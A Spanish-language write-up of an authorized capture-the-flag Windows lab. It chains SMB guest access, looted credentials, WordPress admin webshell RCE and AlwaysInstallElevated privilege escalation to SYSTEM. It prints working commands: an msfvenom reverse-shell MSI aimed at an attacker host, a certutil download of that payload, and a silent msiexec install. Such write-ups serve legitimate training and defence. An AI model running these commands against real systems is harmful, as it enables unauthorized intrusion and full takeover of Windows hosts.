# SMB guest → WordPress RCE → AlwaysInstallElevated → SYSTEM

> **Writeup sanitizado y orientado a técnica.** Sin flags, credenciales, hosts ni nombre de máquina.

**Tipo:** Windows · Fundamental
**Cadena:** `SMB guest → loot (creds) → WordPress admin → RCE → [shell sin SeImpersonate] → AlwaysInstallElevated → SYSTEM`

---

## 1. Recon
Windows con **XAMPP** (Apache/PHP + MySQL), **FileZilla FTP** y **SMB**. FTP anónimo cerrado.

## 2. Foothold — SMB guest → WordPress
> **Lección — prueba `guest` en SMB.** Con sesión de invitado (`smbclient //IP/<share> -U guest`, contraseña vacía) había un recurso compartido accesible con un `passwords.txt`: en su mayoría contraseñas **por defecto** de la plataforma web + **una credencial real** (la única que no era default).

> **Lección — reutiliza los NOMBRES que ya has visto, no solo wordlists.** El WordPress no estaba en `/`; su ruta coincidía con el **nombre del recurso SMB**. Las rutas *custom* (bautizadas con el nombre de la máquina o de un share) **no salen en wordlists genéricas** → un `ffuf` estándar las pierde. Alimenta la enumeración con los nombres que la caja ya te dio (shares, hostname, usuarios) como rutas y credenciales candidatas.

Con la credencial real en el panel de WordPress → RCE por el camino clásico: **plugin malicioso** (`.zip` con cabecera `/* Plugin Name */`) o, más fiable, **editar `404.php`** de un tema por el Theme Editor. La webshell cuelga del subdirectorio del WP (`/<app>/wp-content/...`).

> **Nota de campo:** cuando WordPress dice *"No valid plugins were found"*, muchas veces **ya ha extraído** los ficheros a `wp-content/plugins/` antes de fallar la validación → prueba la URL de la shell igualmente.

## 3. Privesc — bajar la lista en orden (no bloquearse en el token)
La shell de la web corría como un usuario raso: **`whoami /priv` sin `SeImpersonate`** y grupos sin nada jugoso. Aquí es fácil bloquearse.

> **Lección principal — la escalada en Windows casi nunca es el token; recorre un ORDEN fijo.** Token (nada) → credenciales guardadas (nada) → **AlwaysInstallElevated** → servicios → tareas. Quedarse mirando `/priv`/`/groups` vacíos y rendirse es el error; el vector estaba tres pasos más abajo.

> **Lección — AlwaysInstallElevated.** Las **DOS** claves de registro a `0x1` (HKLM **y** HKCU) dejan instalar un `.msi` **como SYSTEM**, sin necesitar ningún privilegio del token:
> ```
> reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> ```
> ```bash
> msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=443 -f msi -o evil.msi
> ```
> ```cmd
> certutil -urlcache -f http://KALI/evil.msi C:\Windows\Temp\evil.msi
> msiexec /quiet /qn /i C:\Windows\Temp\evil.msi      :: listener antes -> SYSTEM
> ```

> **Lección — shell de msfvenom = `cmd`, no PowerShell.** Los cmdlets (`Get-CimInstance`) fallan; usa `wmic`, `reg query`, `findstr` nativos, o prefija `powershell -c`.

## Qué me llevo
- **SMB `guest`** es un primer disparo barato; un share puede regalar credenciales.
- **Reutiliza nombres vistos** (share, hostname) como rutas/credenciales — las rutas custom no están en wordlists.
- **Privesc Windows = recorrer un orden fijo** (token → creds → AlwaysInstallElevated → servicios → tareas), no quedarse clavado en `/priv`.
- **AlwaysInstallElevated** (2 claves a `0x1`) → `.msi` malicioso = SYSTEM, sin privilegios del token.
- Shell de msfvenom = `cmd` → herramientas nativas (`wmic`/`reg`/`findstr`).

<sub>⚠️ Contenido educativo sobre un laboratorio autorizado. Flags y credenciales redactadas.</sub>
